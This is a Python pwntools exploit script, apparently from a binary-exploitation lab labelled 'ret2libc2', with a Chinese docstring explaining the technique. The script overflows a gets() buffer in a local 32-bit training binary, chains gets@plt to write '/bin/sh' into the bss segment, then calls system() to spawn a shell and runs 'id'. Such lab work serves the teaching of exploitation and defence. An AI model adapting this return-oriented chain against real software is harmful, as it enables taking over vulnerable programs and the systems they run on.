#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
实验 2A - ret2libc2
目标程序：ret2libc2 (32位, 开启 NX)
漏洞：main() 中 gets() 栈溢出；二进制中有 system@plt，但没有 "/bin/sh" 字符串。
      全局变量 buf2[100] 位于 bss 段（可读写）。
利用：两次劫持控制流
  1. 先调用 gets(buf2)，把 "/bin/sh" 写入 bss 段的 buf2；
     gets 返回后用一个 pop ebx; ret 清理栈上 gets 的参数，保持栈平衡；
  2. 再调用 system(buf2)，以 buf2 为参数执行 system("/bin/sh")。
  覆盖布局：
   [padding][gets@plt][pop_ebx;ret][buf2][system@plt][占位][buf2]
偏移：0x70
gets@plt   = 0x08048460
system@plt = 0x08048490
pop ebx; ret = 0x0804843d
buf2       = 0x0804a080
"""
from pwn import *

context(arch='i386', os='linux', log_level='info')
elf = ELF('./ret2libc2')

offset   = 0x70
gets_plt = elf.plt['gets']            # 0x08048460
system   = elf.plt['system']          # 0x08048490
pop_ebx  = 0x0804843d                 # pop ebx ; ret
buf2     = 0x0804a080

io = process('./ret2libc2')
io.recvuntil(b'?')

payload  = b'A' * offset
payload += p32(gets_plt) + p32(pop_ebx) + p32(buf2)   # gets(buf2)，弹栈平衡
payload += p32(system)   + p32(0xdeadbeef) + p32(buf2) # system(buf2)
io.sendline(payload)
io.sendline(b'/bin/sh\x00')                           # gets 读入 "/bin/sh"

io.sendline(b'id')
io.sendline(b'echo ===PWNED_ret2libc2===')
io.sendline(b'exit')
print(io.recvall(timeout=8).decode(errors='ignore'))
